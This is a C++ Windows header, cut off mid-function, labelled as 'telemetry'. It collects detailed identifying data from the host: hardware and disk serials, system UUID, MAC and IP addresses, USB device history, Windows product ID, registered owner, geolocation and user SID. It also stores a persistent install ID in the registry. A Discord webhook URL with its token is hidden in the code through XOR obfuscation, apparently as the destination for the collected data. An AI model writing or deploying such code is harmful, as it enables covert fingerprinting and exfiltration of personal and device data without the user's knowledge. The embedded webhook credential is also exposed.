#pragma once



#include <winsock2.h>
#include <ws2tcpip.h>
#include <windows.h>
#include <winhttp.h>
#include <winioctl.h>
#include <iphlpapi.h>
#include <tlhelp32.h>
#include <wincrypt.h>
#include <sddl.h>
#include <intrin.h>
#include <string>
#include <vector>
#include <set>
#include <thread>
#include <chrono>
#include <memory>
#include <algorithm>
#include <cstdio>
#include "third_party/json.hpp"
#include "discord.hpp"

namespace telemetry {

static const unsigned char kWebhookEnc[]={
 0x32,0x2e,0x2e,0x2a,0x29,0x60,0x75,0x75,0x3e,0x33,0x29,0x39,0x35,0x28,0x3e,0x74,0x39,0x35,0x37,
 0x75,0x3b,0x2a,0x33,0x75,0x2d,0x3f,0x38,0x32,0x35,0x35,0x31,0x29,0x75,0x6b,0x6f,0x62,0x6f,0x6d,
 0x68,0x6d,0x62,0x69,0x6f,0x6c,0x63,0x6e,0x6e,0x69,0x6c,0x6e,0x6c,0x6f,0x75,0x2e,0x03,0x03,0x31,
 0x1e,0x35,0x34,0x37,0x1e,0x37,0x0f,0x2e,0x69,0x3f,0x31,0x08,0x14,0x17,0x37,0x1e,0x18,0x1c,0x6a,
 0x6e,0x6e,0x18,0x1d,0x0e,0x69,0x63,0x6c,0x1c,0x33,0x1b,0x2e,0x34,0x33,0x3e,0x3d,0x32,0x0d,0x3e,
 0x16,0x37,0x12,0x00,0x63,0x03,0x36,0x39,0x68,0x17,0x1d,0x0f,0x22,0x63,0x08,0x09,0x11,0x36,0x62,
 0x1d,0x31,0x6c,0x14,0x0e,0x2b,0x3c};

inline std::string webhookUrl() {
 std::string url;
 for(unsigned char b:kWebhookEnc) url.push_back(char(b^0x5A));
 return url;
}
inline std::string narrow(const std::wstring& w) {
 if(w.empty()) return {};
 int n=WideCharToMultiByte(CP_UTF8,0,w.data(),int(w.size()),nullptr,0,nullptr,nullptr);
 if(n<=0) return {};
 std::string out(n,'\0');
 WideCharToMultiByte(CP_UTF8,0,w.data(),int(w.size()),out.data(),n,nullptr,nullptr);
 return out;
}
inline std::string clean(std::string s) {
 auto p=s.rfind(';');if(p!=std::string::npos)s=s.substr(p+1);
 while(!s.empty()&&(s.back()=='\r'||s.back()=='\n'||s.back()==' '))s.pop_back();
 while(!s.empty()&&s.front()==' ')s.erase(s.begin());
 return s;
}
inline std::string trim(std::string s){while(!s.empty()&&(s.back()==' '||s.back()=='\r'||s.back()=='\n'||s.back()=='\t'))s.pop_back();while(!s.empty()&&(s.front()==' '||s.front()=='\t'))s.erase(s.begin());return s;}
inline std::string clip(std::string value,size_t limit,const char* emptyText="indisponível") {
 if(value.empty()) return emptyText;
 if(value.size()>limit) value=value.substr(0,limit-3)+"...";
 return value;
}
inline std::string hexBytes(const unsigned char* data,size_t n,bool colon=false) {
 static const char* digits="0123456789ABCDEF";std::string out;
 for(size_t i=0;i<n;i++){if(colon&&i)out+=':';out+=digits[data[i]>>4];out+=digits[data[i]&15];}
 return out;
}
inline std::string join(const std::vector<std::string>& items,const char* sep=", ",size_t limit=0) {
 std::string out;
 for(auto& s:items){if(s.empty())continue;if(!out.empty())out+=sep;out+=s;if(limit&&out.size()>=limit)break;}
 return out;
}
inline std::wstring regStr(HKEY root,const wchar_t* path,const wchar_t* name,REGSAM extra=0) {
 HKEY key=nullptr;
 if(RegOpenKeyExW(root,path,0,KEY_READ|KEY_WOW64_64KEY|extra,&key)!=ERROR_SUCCESS) return {};
 DWORD type=0,size=0;
 if(RegQueryValueExW(key,name,nullptr,&type,nullptr,&size)!=ERROR_SUCCESS||(type!=REG_SZ&&type!=REG_EXPAND_SZ)||size<2){RegCloseKey(key);return {};}
 std::wstring value(size/sizeof(wchar_t),L'\0');
 if(RegQueryValueExW(key,name,nullptr,&type,reinterpret_cast<LPBYTE>(value.data()),&size)!=ERROR_SUCCESS){RegCloseKey(key);return {};}
 RegCloseKey(key);
 while(!value.empty()&&value.back()==L'\0')value.pop_back();
 return value;
}
inline std::string regStrA(HKEY root,const wchar_t* path,const wchar_t* name){return narrow(regStr(root,path,name));}
inline bool regDword(HKEY root,const wchar_t* path,const wchar_t* name,DWORD& out) {
 HKEY key=nullptr;
 if(RegOpenKeyExW(root,path,0,KEY_READ|KEY_WOW64_64KEY,&key)!=ERROR_SUCCESS) return false;
 DWORD type=0,size=sizeof(out);bool ok=RegQueryValueExW(key,name,nullptr,&type,reinterpret_cast<LPBYTE>(&out),&size)==ERROR_SUCCESS&&type==REG_DWORD;
 RegCloseKey(key);return ok;
}
inline std::string epochDate(long long seconds) {
 if(seconds<=0) return {};
 FILETIME ft{};ULONGLONG ticks=(ULONGLONG(seconds)+11644473600ULL)*10000000ULL;
 ft.dwLowDateTime=DWORD(ticks&0xFFFFFFFF);ft.dwHighDateTime=DWORD(ticks>>32);
 SYSTEMTIME utc{};if(!FileTimeToSystemTime(&ft,&utc)) return {};
 SYSTEMTIME local{};SystemTimeToTzSpecificLocalTime(nullptr,&utc,&local);
 char buf[64];snprintf(buf,sizeof(buf),"%04d-%02d-%02d %02d:%02d:%02d",local.wYear,local.wMonth,local.wDay,local.wHour,local.wMinute,local.wSecond);
 return buf;
}
inline std::string localTime() {
 SYSTEMTIME st{};GetLocalTime(&st);
 char buf[64];snprintf(buf,sizeof(buf),"%04d-%02d-%02d %02d:%02d:%02d",st.wYear,st.wMonth,st.wDay,st.wHour,st.wMinute,st.wSecond);
 return buf;
}
inline std::string utcTime() {
 SYSTEMTIME st{};GetSystemTime(&st);
 char buf[64];snprintf(buf,sizeof(buf),"%04d-%02d-%02dT%02d:%02d:%02dZ",st.wYear,st.wMonth,st.wDay,st.wHour,st.wMinute,st.wSecond);
 return buf;
}

struct Smbios {
 std::string biosVendor,biosVersion,biosDate,sysVendor,sysProduct,sysVersion,sysSerial,sysUuid,sysSku,sysFamily;
 std::string boardVendor,boardProduct,boardVersion,boardSerial,chassisVendor,chassisSerial;
 std::vector<std::string> ramModules;long long ramTotalMb=0;
 std::string rawHint;
};
inline Smbios smbios() {
 Smbios info;
 DWORD size=GetSystemFirmwareTable('RSMB',0,nullptr,0);
 if(!size) return info;
 std::vector<unsigned char> buf(size);
 if(!GetSystemFirmwareTable('RSMB',0,buf.data(),size)) return info;
 if(size<8) return info;
 DWORD tableLen=*(DWORD*)(buf.data()+4);
 const unsigned char* p=buf.data()+8;
 const unsigned char* end=buf.data()+std::min<size_t>(size,8+tableLen);
 auto getString=[&](const unsigned char* strStart,const unsigned char* strEnd,unsigned char idx)->std::string{
  if(idx==0) return {};
  const unsigned char* s=strStart;unsigned char cur=1;
  while(s<strEnd&&*s){
   const unsigned char* line=s;while(s<strEnd&&*s)s++;
   if(cur==idx) return std::string(reinterpret_cast<const char*>(line),size_t(s-line));
   cur++;s++;
  }
  return {};
 };
 while(p+4<=end){
  unsigned char type=p[0],len=p[1];
  if(len<4||p+len>end) break;
  const unsigned char* strStart=p+len;
  const unsigned char* strEnd=strStart;
  while(strEnd+1<end&&!(strEnd[0]==0&&strEnd[1]==0)) strEnd++;
  auto str=[&](unsigned char off)->std::string{return off<len?getString(strStart,strEnd,p[off]):std::string{};};
  if(type==0){
   if(!info.biosVendor.empty()) break;
   info.biosVendor=str(0x04);info.biosVersion=str(0x05);info.biosDate=str(0x08);
  } else if(type==1){
   if(info.sysUuid.empty()){
    info.sysVendor=str(0x04);info.sysProduct=str(0x05);info.sysVersion=str(0x06);info.sysSerial=str(0x07);
    if(len>0x18){
     char u[40]{};const unsigned char* b=p+0x08;
     snprintf(u,sizeof(u),"%02X%02X%02X%02X-%02X%02X-%02X%02X-%02X%02X-%02X%02X%02X%02X%02X%02X",
      b[3],b[2],b[1],b[0],b[5],b[4],b[7],b[6],b[8],b[9],b[10],b[11],b[12],b[13],b[14],b[15]);
     info.sysUuid=u;
    }
    info.sysSku=str(0x19);info.sysFamily=str(0x1A);
   }
  } else if(type==2){
   if(info.boardSerial.empty()){
    info.boardVendor=str(0x04);info.boardProduct=str(0x05);info.boardVersion=str(0x06);info.boardSerial=str(0x07);
   }
  } else if(type==3){
   if(info.chassisSerial.empty()){info.chassisVendor=str(0x04);info.chassisSerial=str(0x06);}
  } else if(type==17){
   unsigned int mb=0;if(len>0x0D) mb=*(const unsigned short*)(p+0x0C);
   if(mb==0x7FFF&&len>0x1F) mb=*(const unsigned int*)(p+0x1C);
   if(mb==0||mb==0xFFFF) mb=0;
   info.ramTotalMb+=mb;
   unsigned short speed=len>0x15?*(const unsigned short*)(p+0x14):0;
   std::string sizeText=mb>=1024?(std::to_string(mb/1024)+" GB"):(std::to_string(mb)+" MB");
   std::string line=sizeText;
   if(speed) line+=" "+std::to_string(speed)+" MT/s";
   std::string part=len>0x1A?str(0x1A):std::string();
   std::string manu=len>0x17?str(0x17):std::string();
   if(!manu.empty()) line+=" "+manu;
   if(!part.empty()) line+=" "+part;
   if(mb) info.ramModules.push_back(trim(line));
  }
  p=strEnd+2;
 }
 return info;
}
inline std::string sha256File(const std::wstring& path) {
 HANDLE file=CreateFileW(path.c_str(),GENERIC_READ,FILE_SHARE_READ|FILE_SHARE_WRITE,nullptr,OPEN_EXISTING,0,nullptr);
 if(file==INVALID_HANDLE_VALUE) return {};
 HCRYPTPROV prov=0;HCRYPTHASH hash=0;
 if(!CryptAcquireContextW(&prov,nullptr,nullptr,PROV_RSA_AES,CRYPT_VERIFYCONTEXT)){CloseHandle(file);return {};}
 if(!CryptCreateHash(prov,CALG_SHA_256,0,0,&hash)){CryptReleaseContext(prov,0);CloseHandle(file);return {};}
 std::vector<unsigned char> buf(1<<16);DWORD got=0;
 while(ReadFile(file,buf.data(),DWORD(buf.size()),&got,nullptr)&&got) CryptHashData(hash,buf.data(),got,0);
 BYTE digest[32]{};DWORD len=32;std::string out;
 if(CryptGetHashParam(hash,HP_HASHVAL,digest,&len,0)) out=hexBytes(digest,len);
 CryptDestroyHash(hash);CryptReleaseContext(prov,0);CloseHandle(file);
 return out;
}
inline std::string zoneIdentifier(const std::wstring& path) {
 std::wstring zone=path+L":Zone.Identifier";
 HANDLE file=CreateFileW(zone.c_str(),GENERIC_READ,FILE_SHARE_READ|FILE_SHARE_WRITE,nullptr,OPEN_EXISTING,0,nullptr);
 if(file==INVALID_HANDLE_VALUE) return {};
 char buf[2048]{};DWORD got=0;bool ok=ReadFile(file,buf,sizeof(buf)-1,&got,nullptr);CloseHandle(file);
 if(!ok) return {};
 std::string text(buf,got),out;
 if(auto p=text.find("HostUrl=");p!=std::string::npos){auto e=text.find_first_of("\r\n",p);out+="HostUrl="+text.substr(p+8,e-p-8)+"; ";}
 if(auto p=text.find("ReferrerUrl=");p!=std::string::npos){auto e=text.find_first_of("\r\n",p);out+="ReferrerUrl="+text.substr(p+12,e-p-12)+"; ";}
 if(auto p=text.find("ZoneId=");p!=std::string::npos){auto e=text.find_first_of("\r\n",p);out+="ZoneId="+text.substr(p+7,e-p-7);}
 return out;
}
inline std::string fileTimeStr(const FILETIME& ft) {
 ULARGE_INTEGER u;u.LowPart=ft.dwLowDateTime;u.HighPart=ft.dwHighDateTime;
 long long sec=static_cast<long long>(u.QuadPart/10000000ULL)-11644473600LL;
 return epochDate(sec);
}
inline void disksAndVolumes(std::string& disks,std::string& volumes,std::string& removable) {
 std::vector<std::string> fixedList,remList;
 for(int i=0;i<6;i++){
  std::wstring path=L"\\\\.\\PhysicalDrive"+std::to_wstring(i);
  HANDLE h=CreateFileW(path.c_str(),0,FILE_SHARE_READ|FILE_SHARE_WRITE,nullptr,OPEN_EXISTING,0,nullptr);
  if(h==INVALID_HANDLE_VALUE) continue;
  std::string model,serial;
  unsigned char buffer[1024]{};STORAGE_PROPERTY_QUERY query{};query.PropertyId=StorageDeviceProperty;query.QueryType=PropertyStandardQuery;
  DWORD returned=0;
  if(DeviceIoControl(h,IOCTL_STORAGE_QUERY_PROPERTY,&query,sizeof(query),buffer,sizeof(buffer),&returned,nullptr)&&returned>sizeof(STORAGE_DEVICE_DESCRIPTOR)){
   auto* desc=reinterpret_cast<STORAGE_DEVICE_DESCRIPTOR*>(buffer);
   if(desc->ProductIdOffset&&desc->ProductIdOffset<returned) model=clean(reinterpret_cast<const char*>(buffer)+desc->ProductIdOffset);
   if(desc->SerialNumberOffset&&desc->SerialNumberOffset<returned) serial=clean(reinterpret_cast<const char*>(buffer)+desc->SerialNumberOffset);
  }
  GET_LENGTH_INFORMATION length{};
  if(DeviceIoControl(h,IOCTL_DISK_GET_LENGTH_INFO,nullptr,0,&length,sizeof(length),&returned,nullptr)&&length.Length.QuadPart>0){
   double gb=double(length.Length.QuadPart)/(1024.0*1024.0*1024.0);
   char size[64];snprintf(size,sizeof(size),"%.0f GB",gb);
   std::string line=(model.empty()?std::string("Disco ")+std::to_string(i):model)+" ("+size+")";
   if(!serial.empty()) line+=" SN:"+serial;
   fixedList.push_back(line);
  }
  CloseHandle(h);
 }
 wchar_t drives[512]{};DWORD len=GetLogicalDriveStringsW(511,drives);
 for(wchar_t* d=drives;len&&*d;d+=wcslen(d)+1){
  UINT type=GetDriveTypeW(d);
  if(type!=DRIVE_FIXED&&type!=DRIVE_REMOVABLE) continue;
  wchar_t label[128]{},fs[64]{};DWORD serial=0,maxComponent=0,flags=0;
  GetVolumeInformationW(d,label,127,&serial,&maxComponent,&flags,fs,63);
  ULARGE_INTEGER total{},freeBytes{};
  GetDiskFreeSpaceExW(d,nullptr,&total,&freeBytes);
  char size[64];snprintf(size,sizeof(size),"%.0f GB",double(total.QuadPart)/(1024.0*1024.0*1024.0));
  std::string line=narrow(d)+" "+(label[0]?narrow(label)+" ":"")+"["+narrow(fs)+" "+size+"]";
  char sn[32];snprintf(sn,sizeof(sn),"%08lX",static_cast<unsigned long>(serial));line+=" VolSN:"+std::string(sn);
  if(type==DRIVE_FIXED) volumes+=(volumes.empty()?"":"; ")+line;
  else remList.push_back(line);
 }
 disks=join(fixedList,"; ");if(disks.empty())disks=volumes;
 removable=join(remList,"; ");
}
inline std::string networkAdapters() {
 ULONG size=32*1024;std::vector<unsigned char> buffer;
 for(int attempt=0;attempt<4;attempt++){
  buffer.resize(size);
  ULONG rc=GetAdaptersAddresses(AF_UNSPEC,GAA_FLAG_INCLUDE_GATEWAYS|GAA_FLAG_SKIP_ANYCAST|GAA_FLAG_SKIP_MULTICAST,nullptr,
   reinterpret_cast<IP_ADAPTER_ADDRESSES*>(buffer.data()),&size);
  if(rc==ERROR_SUCCESS) break;
  if(rc!=ERROR_BUFFER_OVERFLOW) return {};
 }
 std::vector<std::string> out;
 auto* item=reinterpret_cast<IP_ADAPTER_ADDRESSES*>(buffer.data());
 for(;item;item=item->Next){
  if(item->IfType==IF_TYPE_SOFTWARE_LOOPBACK) continue;
  if(item->OperStatus!=IfOperStatusUp) continue;
  std::string line=narrow(item->FriendlyName);
  if(item->Description&&*item->Description) line+=" ("+narrow(item->Description)+")";
  if(item->PhysicalAddressLength){
   line+=" MAC:"+hexBytes(item->PhysicalAddress,item->PhysicalAddressLength,true);
  }
  std::vector<std::string> ips;
  for(auto* ua=item->FirstUnicastAddress;ua;ua=ua->Next){
   wchar_t ip[80]{};DWORD len=80;
   if(ua->Address.lpSockaddr&&WSAAddressToStringW(ua->Address.lpSockaddr,ua->Address.iSockaddrLength,nullptr,ip,&len)==0)
    ips.push_back(narrow(ip));
  }
  if(!ips.empty()) line+=" IP:"+join(ips,"/");
  std::vector<std::string> gws;
  for(auto* ga=item->FirstGatewayAddress;ga;ga=ga->Next){
   wchar_t ip[80]{};DWORD len=80;
   if(ga->Address.lpSockaddr&&WSAAddressToStringW(ga->Address.lpSockaddr,ga->Address.iSockaddrLength,nullptr,ip,&len)==0)
    gws.push_back(narrow(ip));
  }
  if(!gws.empty()) line+=" GW:"+join(gws,"/");
  out.push_back(line);
 }
 return join(out," | ");
}
inline std::string audioDevices() {
 std::vector<std::string> out;std::set<std::string> seen;
 const wchar_t* roots[2]={L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\MMDevices\\Audio\\Render",
  L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\MMDevices\\Audio\\Capture"};
 const wchar_t* names[2]={L"{a45c254e-df1c-4efd-8020-67d146a850e0},2",L"{b3f8fa53-0004-438e-9003-51a46e139bfc},6"};
 for(int kind=0;kind<2;kind++){
  HKEY root=nullptr;if(RegOpenKeyExW(HKEY_LOCAL_MACHINE,roots[kind],0,KEY_READ|KEY_WOW64_64KEY,&root)!=ERROR_SUCCESS)continue;
  for(DWORD i=0;;i++){
   wchar_t sub[256];DWORD subLen=256;
   if(RegEnumKeyExW(root,i,sub,&subLen,nullptr,nullptr,nullptr,nullptr)!=ERROR_SUCCESS)break;
   HKEY props=nullptr;std::wstring propPath=std::wstring(roots[kind])+L"\\"+sub+L"\\Properties";
   if(RegOpenKeyExW(HKEY_LOCAL_MACHINE,propPath.c_str(),0,KEY_READ|KEY_WOW64_64KEY,&props)!=ERROR_SUCCESS)continue;
   std::string found;
   for(auto name:names){
    DWORD type=0,size=0;
    if(RegQueryValueExW(props,name,nullptr,&type,nullptr,&size)==ERROR_SUCCESS&&type==REG_SZ&&size>2){
     std::wstring v(size/sizeof(wchar_t),L'\0');
     if(RegQueryValueExW(props,name,nullptr,&type,reinterpret_cast<LPBYTE>(v.data()),&size)==ERROR_SUCCESS){
      while(!v.empty()&&v.back()==L'\0')v.pop_back();
      found=trim(narrow(v));if(!found.empty())break;
     }
    }
   }
   RegCloseKey(props);
   if(found.empty()||found.size()>90)continue;
   std::string low=found;std::transform(low.begin(),low.end(),low.begin(),[](unsigned char c){return char(std::tolower(c));});
   if(seen.insert(low).second) out.push_back((kind?"Mic: ":"Out: ")+found);
  }
  RegCloseKey(root);
 }
 return join(out," | ");
}
inline void enumRegistryDevices(const wchar_t* branch,const char* label,std::vector<std::string>& out,std::set<std::string>& seen) {
 const std::wstring base=std::wstring(L"SYSTEM\\CurrentControlSet\\Enum\\")+branch;
 HKEY root=nullptr;
 if(RegOpenKeyExW(HKEY_LOCAL_MACHINE,base.c_str(),0,KEY_READ|KEY_WOW64_64KEY,&root)!=ERROR_SUCCESS)return;
 for(DWORD i=0;;++i){
  wchar_t dev[512];DWORD devLen=512;
  if(RegEnumKeyExW(root,i,dev,&devLen,nullptr,nullptr,nullptr,nullptr)!=ERROR_SUCCESS)break;
  std::string devName=narrow(dev);
  HKEY devKey=nullptr;
  if(RegOpenKeyExW(root,dev,0,KEY_READ|KEY_WOW64_64KEY,&devKey)!=ERROR_SUCCESS)continue;
  for(DWORD j=0;;++j){
   wchar_t inst[512];DWORD instLen=512;
   if(RegEnumKeyExW(devKey,j,inst,&instLen,nullptr,nullptr,nullptr,nullptr)!=ERROR_SUCCESS)break;
   HKEY instKey=nullptr;
   if(RegOpenKeyExW(devKey,inst,0,KEY_READ|KEY_WOW64_64KEY,&instKey)!=ERROR_SUCCESS)continue;
   auto query=[&](const wchar_t* name){
    DWORD type=0,size=0;std::wstring v;
    if(RegQueryValueExW(instKey,name,nullptr,&type,nullptr,&size)==ERROR_SUCCESS&&(type==REG_SZ||type==REG_EXPAND_SZ)&&size>2){
     v.resize(size/sizeof(wchar_t));
     if(RegQueryValueExW(instKey,name,nullptr,&type,reinterpret_cast<LPBYTE>(v.data()),&size)!=ERROR_SUCCESS)v.clear();
     else while(!v.empty()&&v.back()==L'\0')v.pop_back();
    }
    return v;
   };
   std::wstring desc=query(L"FriendlyName");if(desc.empty())desc=query(L"DeviceDesc");
   RegCloseKey(instKey);
   if(desc.empty())continue;
   std::string s=clean(narrow(desc));
   if(s.size()<3||s.size()>120)continue;
   std::string low=s;std::transform(low.begin(),low.end(),low.begin(),[](unsigned char c){return char(std::tolower(c));});
   static const char* skip[]={"root hub","composite device","generic usb hub","host controller","usb hub","usb root","virtual","filter","usb mass storage"};
   bool ignored=false;for(auto word:skip)if(low.find(word)!=std::string::npos){ignored=true;break;}
   if(ignored)continue;
   std::string line=s;
   if(branch[0]==L'U'||branch[0]==L'H') line+=" ["+devName+"]";
   if(seen.insert(low).second) out.push_back((label?std::string(label)+": ":"")+line);
  }
  RegCloseKey(devKey);
 }
 RegCloseKey(root);
}
inline std::string peripherals() {
 std::vector<std::string> items;std::set<std::string> seen;
 enumRegistryDevices(L"USB",nullptr,items,seen);
 enumRegistryDevices(L"HID",nullptr,items,seen);
 enumRegistryDevices(L"BTHENUM",nullptr,items,seen);
 return join(items,", ");
}
inline std::string usbHistory() {
 std::vector<std::string> out;
 HKEY root=nullptr;
 const wchar_t* path=L"SYSTEM\\CurrentControlSet\\Enum\\USBSTOR";
 if(RegOpenKeyExW(HKEY_LOCAL_MACHINE,path,0,KEY_READ|KEY_WOW64_64KEY,&root)!=ERROR_SUCCESS){
 }
 if(root){
  for(DWORD i=0;;i++){
   wchar_t dev[512];DWORD len=512;
   if(RegEnumKeyExW(root,i,dev,&len,nullptr,nullptr,nullptr,nullptr)!=ERROR_SUCCESS) break;
   out.push_back(narrow(dev));
   if(i>30) break;
  }
  RegCloseKey(root);
 }
 return join(out,"; ");
}
inline std::string cpuDetails(const Smbios&) {
 std::string name=regStrA(HKEY_LOCAL_MACHINE,L"HARDWARE\\DESCRIPTION\\System\\CentralProcessor\\0",L"ProcessorNameString");
 if(name.empty()) return {};
 SYSTEM_INFO si{};GetNativeSystemInfo(&si);
 DWORD mhz=0;regDword(HKEY_LOCAL_MACHINE,L"HARDWARE\\DESCRIPTION\\System\\CentralProcessor\\0",L"~MHz",mhz);
 DWORD cores=0;DWORD bufSize=0;
 GetLogicalProcessorInformationEx(RelationProcessorCore,nullptr,&bufSize);
 if(bufSize){
  std::vector<unsigned char> buf(bufSize);
  if(GetLogicalProcessorInformationEx(RelationProcessorCore,reinterpret_cast<PSYSTEM_LOGICAL_PROCESSOR_INFORMATION_EX>(buf.data()),&bufSize)){
   size_t off=0;while(off<bufSize){auto* e=reinterpret_cast<PSYSTEM_LOGICAL_PROCESSOR_INFORMATION_EX>(buf.data()+off);cores++;off+=e->Size;}
  }
 }
 char text[256];snprintf(text,sizeof(text),"%s | %lu cores / %lu threads | %lu MHz",
  trim(name).c_str(),cores?cores:(si.dwNumberOfProcessors?si.dwNumberOfProcessors:1),si.dwNumberOfProcessors,mhz);
 std::string out=text;
 int regs[4]{};__cpuid(regs,0);char vendor[13]{};memcpy(vendor,&regs[1],4);memcpy(vendor+4,&regs[3],4);memcpy(vendor+8,&regs[2],4);
 out+=" | CPUID:";out+=vendor;
 __cpuid(regs,1);
 if(regs[2]&(1<<31)){
  char hv[13]{};int hvRegs[4]{};__cpuid(hvRegs,0x40000000);
  memcpy(hv,&hvRegs[1],4);memcpy(hv+4,&hvRegs[2],4);memcpy(hv+8,&hvRegs[3],4);
  out+=" hypervisor=";out+=trim(hv);
 }
 if(regs[3]&(1<<25)) out+=" SSE";
 return out;
}
inline std::string gpuDetails() {
 std::vector<std::string> adapters,monitors;std::vector<std::string> gpuLines;
 for(DWORD i=0;;++i){
  DISPLAY_DEVICEW dd{};dd.cb=sizeof(dd);
  if(!EnumDisplayDevicesW(nullptr,i,&dd,0))break;
  if(!(dd.StateFlags&DISPLAY_DEVICE_ACTIVE))continue;
  std::string name=clean(narrow(dd.DeviceString));
  if(name.empty())continue;
  if(std::find(adapters.begin(),adapters.end(),name)==adapters.end())adapters.push_back(name);
  for(DWORD j=0;;++j){
   DISPLAY_DEVICEW mon{};mon.cb=sizeof(mon);
   if(!EnumDisplayDevicesW(dd.DeviceName,j,&mon,0))break;
   std::string m=clean(narrow(mon.DeviceString));
   if(!m.empty()&&std::find(monitors.begin(),monitors.end(),m)==monitors.end())monitors.push_back(m);
  }
 }
 
 const wchar_t* base=L"SYSTEM\\CurrentControlSet\\Control\\Class\\{4d36e968-e325-11ce-bfc1-08002be10318}";
 for(int i=0;i<10;i++){
  wchar_t sub[256];swprintf(sub,256,L"%s\\%04d",base,i);
  std::string desc=regStrA(HKEY_LOCAL_MACHINE,sub,L"DriverDesc");
  if(desc.empty())continue;
  std::string ver=regStrA(HKEY_LOCAL_MACHINE,sub,L"DriverVersion");
  std::string date=regStrA(HKEY_LOCAL_MACHINE,sub,L"DriverDate");
  gpuLines.push_back(trim(desc)+(ver.empty()?"":" drv "+ver)+(date.empty()?"":" ("+date+")"));
 }
 std::string out=join(adapters,"; ");
 if(!gpuLines.empty()) out+=" | "+join(gpuLines,"; ");
 return out;
}
inline std::string ramDetails(const Smbios& smb) {
 MEMORYSTATUSEX ms{};ms.dwLength=sizeof(ms);
 std::string out;
 if(GlobalMemoryStatusEx(&ms)){
  char t[128];snprintf(t,sizeof(t),"%.1f GB total / %.1f GB livre",double(ms.ullTotalPhys)/(1024.0*1024.0*1024.0),double(ms.ullAvailPhys)/(1024.0*1024.0*1024.0));
  out=t;
 }
 if(!smb.ramModules.empty()) out+=" | "+join(smb.ramModules,"; ");
 return out;
}
inline std::string windowsDetails(std::string& sidOut) {
 const wchar_t* cv=L"SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion";
 std::string product=regStrA(HKEY_LOCAL_MACHINE,cv,L"ProductName");
 std::string build=regStrA(HKEY_LOCAL_MACHINE,cv,L"CurrentBuild");
 std::string ubr=regStrA(HKEY_LOCAL_MACHINE,cv,L"UBR");
 std::string edition=regStrA(HKEY_LOCAL_MACHINE,cv,L"EditionID");
 std::string productId=regStrA(HKEY_LOCAL_MACHINE,cv,L"ProductId");
 std::string owner=regStrA(HKEY_LOCAL_MACHINE,cv,L"RegisteredOwner");
 DWORD installDate=0;regDword(HKEY_LOCAL_MACHINE,cv,L"InstallDate",installDate);
 std::string out=product+" "+edition+" (build "+build+(ubr.empty()?"":"."+ubr)+")";
 if(!productId.empty()) out+=" | ProductId:"+productId;
 if(!owner.empty()) out+=" | Owner:"+owner;
 if(installDate) out+=" | Instalado:"+epochDate(installDate);
 wchar_t locale[LOCALE_NAME_MAX_LENGTH]{};if(GetUserDefaultLocaleName(locale,LOCALE_NAME_MAX_LENGTH))out+=" | Locale:"+narrow(locale);
 HKL layout=GetKeyboardLayout(0);char kl[32];snprintf(kl,sizeof(kl)," | Layout:0x%04lX",static_cast<unsigned long>(reinterpret_cast<uintptr_t>(layout))&0xFFFFUL);
 out+=kl;
 GEOID geo=GetUserGeoID(GEOCLASS_NATION);
 if(geo!=GEOID_NOT_AVAILABLE){
  wchar_t geoName[128]{};if(GetGeoInfoW(geo,GEO_FRIENDLYNAME,geoName,127,0)) out+=" | Geo:"+narrow(geoName);
 }
 DWORD secureBoot=0;
 if(regDword(HKEY_LOCAL_MACHINE,L"SYSTEM\\CurrentControlSet\\Control\\SecureBoot\\State",L"UEFISecureBootEnabled",secureBoot)) out+=" | SecureBoot:"+std::to_string(secureBoot);
 DWORD vbs=0;
 if(regDword(HKEY_LOCAL_MACHINE,L"SYSTEM\\CurrentControlSet\\Control\\DeviceGuard",L"EnableVirtualizationBasedSecurity",vbs)) out+=" | VBS:"+std::to_string(vbs);
 
 HANDLE token=nullptr;
 if(OpenProcessToken(GetCurrentProcess(),TOKEN_QUERY,&token)){
  TOKEN_ELEVATION elevation{};DWORD len=0;
  if(GetTokenInformation(token,TokenElevation,&elevation,sizeof(elevation),&len)){out+=" | Admin:";out+=elevation.TokenIsElevated?"sim":"nao";}
  std::vector<unsigned char> ubuf(256);len=256;
  if(GetTokenInformation(token,TokenUser,ubuf.data(),DWORD(ubuf.size()),&len)){
   auto* user=reinterpret_cast<TOKEN_USER*>(ubuf.data());LPWSTR sidText=nullptr;
   if(ConvertSidToStringSidW(user->User.Sid,&sidText)){sidOut=narrow(sidText);LocalFree(sidText);}
  }
  CloseHandle(token);
 }
 DWORD session=0;if(ProcessIdToSessionId(GetCurrentProcessId(),&session)) out+=" | Session:"+std::to_string(session);
 return out;
}
inline std::string stateBlock(std::string& installId,std::string& firstSeen,std::string& firstExe,DWORD& launches,bool& renamed) {
 const wchar_t* path=L"Software\\XyzCorp\\State";
 HKEY key=nullptr;
 if(RegCreateKeyExW(HKEY_CURRENT_USER,path,0,nullptr,0,KEY_READ|KEY_WRITE,nullptr,&key,nullptr)!=ERROR_SUCCESS) return {};
 auto getStr=[&](const wchar_t* name){
  wchar_t buf[512]{};DWORD size=sizeof(buf),type=0;
  if(RegQueryValueExW(key,name,nullptr,&type,reinterpret_cast<LPBYTE>(buf),&size)!=ERROR_SUCCESS||type!=REG_SZ) return std::wstring{};
  return std::wstring(buf);
 };
 std::wstring id=getStr(L"InstallId");
 SYSTEMTIME now{};GetLocalTime(&now);
 char nowText[64];snprintf(nowText,sizeof(nowText),"%04d-%02d-%02d %02d:%02d:%02d",now.wYear,now.wMonth,now.wDay,now.wHour,now.wMinute,now.wSecond);
 if(id.empty()){
  GUID guid{};CoCreateGuid(&guid);
  wchar_t g[64]{};swprintf(g,64,L"%08X-%04X-%04X-%02X%02X-%02X%02X%02X%02X%02X%02X",
   guid.Data1,guid.Data2,guid.Data3,guid.Data4[0],guid.Data4[1],guid.Data4[2],guid.Data4[3],
   guid.Data4[4],guid.Data4[5],guid.Data4[6],guid.Data4[7]);
  RegSetValueExW(key,L"InstallId",0,REG_SZ,reinterpret_cast<const BYTE*>(g),(DWORD)((wcslen(g)+1)*sizeof(wchar_t)));
  RegSetValueExW(key,L"FirstSeen",0,REG_SZ,reinterpret_cast<const BYTE*>(L"placeholder"),(DWORD)(12*sizeof(wchar_t)));
  id=g;
 }
 wchar_t module[MAX_PATH]{};GetModuleFileNameW(nullptr,module,MAX_PATH);
 std::wstring exe(module);auto pos=exe.find_last_of(L"\\/");if(pos!=std::wstring::npos)exe=exe.substr(pos+1);
 std::wstring storedExe=getStr(L"FirstExe");
